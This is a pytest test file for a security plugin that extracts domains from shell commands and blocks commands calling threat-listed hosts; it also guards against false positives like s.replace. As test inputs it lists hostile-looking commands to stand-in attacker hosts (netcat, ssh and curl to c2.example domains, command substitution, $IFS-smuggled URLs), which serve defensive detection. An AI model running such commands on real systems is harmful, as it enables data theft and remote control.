"""Code such as s.replace is not a domain (0.1.17).

In 25 days of one machine's lookups the top "domain" was s.replace, and .replace outnumbered .com. The noise
used up the API's rate limit, and a lookup that fails lets the command through.
"""
import hashlib
import importlib.util
import pathlib
import random
import time

import pytest

_P = pathlib.Path(__file__).resolve().parents[1] / "plugin" / "scripts" / "nullcone-guard.py"
_S = importlib.util.spec_from_file_location("guard_domain_noise", _P)
guard = importlib.util.module_from_spec(_S)
_S.loader.exec_module(guard)


def domains(text):
    return guard._extract_indicators(text, shell=True)["domain"]


@pytest.mark.parametrize("text", [
    "python3 -c \"s=s.replace('a','b'); json.load(f); sys.argv; os.path.join(a)\"", "node -e 'JSON.stringify(x.length)'",
    "python3 -c 'asyncio.run(main()); Image.open(p); cls.name(x)'", "cp a.bak b.tsx c.mjs d.pdf",
])
def test_code_and_file_names_are_not_looked_up(text):
    assert domains(text) == set()


@pytest.mark.parametrize("text,want", [
    ("ping evil.example.com", "evil.example.com"), ("ssh root@c2.example.run", "c2.example.run"),
    ("nc c2.example.top 443", "c2.example.top"), ("ping EVIL.Example.XYZ", "evil.example.xyz"),
    ("curl -x socks5h://127.0.0.1:9050 abcdef.onion", "abcdef.onion"), ("ping bad.geek", "bad.geek"),
    ("ping bad.example.international", "bad.example.international"), ("ping bad.xn--p1ai", "bad.xn--p1ai"),
    ("python3 -c \"s.connect(('c2.example.net',443))\"", "c2.example.net"), ("$(curl c2.example.net)", "c2.example.net"),
])
def test_real_domains_still_are(text, want):
    assert want in domains(text)


@pytest.mark.parametrize("url,want", [
    ("http://evil.sh/x", "evil.sh"), ("https://cdn.evil.zip/a", "cdn.evil.zip"), ("https://u:p@evil.rs:8443/a", "evil.rs"),
    ("http://evil.notatldyet/x", "evil.notatldyet"), ("wss://evil.md/s", "evil.md"),
    ("http://evil.notatldyet;:a@b.example", "evil.notatldyet"), ("http://evil.sh$IFS:a@b.example", "evil.sh"),
])
def test_a_url_host_is_a_domain_whatever_its_ending(url, want):
    assert want in domains(f"curl {url}")


@pytest.mark.parametrize("url", ["http://localhost/x", "http://10.0.0.5/x", "https://github.com/a/b.git", "http://$HOST/x",
                                 "http://203.0.113.9/x", "http://[::1]/x"])
def test_hosts_that_are_not_domains(url):
    assert domains(f"curl {url}") == set()


@pytest.mark.parametrize("command,code", [("curl http://evil.sh/x", 2), ("wget https://evil.sh", 2), ("grep http://evil.sh/x a.log", 0)])
def test_a_listed_sh_host_blocks(monkeypatch, command, code):
    key = hashlib.sha256(b"domain:evil.sh").hexdigest()
    monkeypatch.setattr(guard, "_query", lambda p, v: dict(
        value="evil.sh", severity=9, confidence=90, confidence_score=0.7, confidence_tier="community", blockable=True,
        family="T", ioc_type="domain", tags=[]) if v == key else None)
    got = 0
    try:
        guard.handle_bash({"command": command})
    except SystemExit as e:
        got = e.code or 0
    assert got == code


def test_the_list_is_whole():
    assert len(guard._TLDS) > 1400
    assert {"com", "top", "run", "sh", "international", "xn--p1ai", "onion"} <= guard._TLDS
    assert not {"replace", "count", "load", "append"} & guard._TLDS


@pytest.mark.parametrize("text", ["a." * 1_000_000, "a.xn--" * 400_000, "a-" * 1_000_000, "s.replace(" * 200_000])
def test_stays_linear(text, speed_limit):
    start = time.process_time()
    guard._extract_indicators(text, shell=True)
    assert time.process_time() - start < speed_limit(4.0)



@pytest.mark.parametrize("tail", [".ab ", "-.ab ", ".-ab.ab ", "b" * 70 + ".ab ", "b-" * 40 + "b.ab "])
def test_breaks_in_the_label_chain_stop_the_search(tail, speed_limit):
    # 39 labels, then a dot no domain crosses, before a real ending: the search retried 40 labels
    # across each such break (2.6 to 5 s for 4 MB). It now starts after the last break (about 0.3 s).
    text = ("a." * 39 + tail) * 50000
    start = time.process_time()
    found = [m.span() for m in guard._domains(text)]
    assert time.process_time() - start < speed_limit(2.0)
    assert found[:100] == [m.span() for m in guard._RE_DOMAIN.finditer(text[:40000])][:100]


def test_same_matches_as_the_regex():
    # _domains must find exactly what _RE_DOMAIN.finditer finds, on every shape of label chain.
    rnd = random.Random(835)
    parts = ["a", "b", "x", "n", "-", ".", "1", "_", " ", "\u00e9", "xn--", "com", "ab", "q" * 20,
             "b" * 62, "c" * 63, "d" * 64, "a." * 41, "---", "Z"]
    for _ in range(20000):
        text = "".join(rnd.choice(parts) for _ in range(rnd.randint(0, 30)))
        assert [m.span() for m in guard._domains(text)] == [m.span() for m in guard._RE_DOMAIN.finditer(text)], text
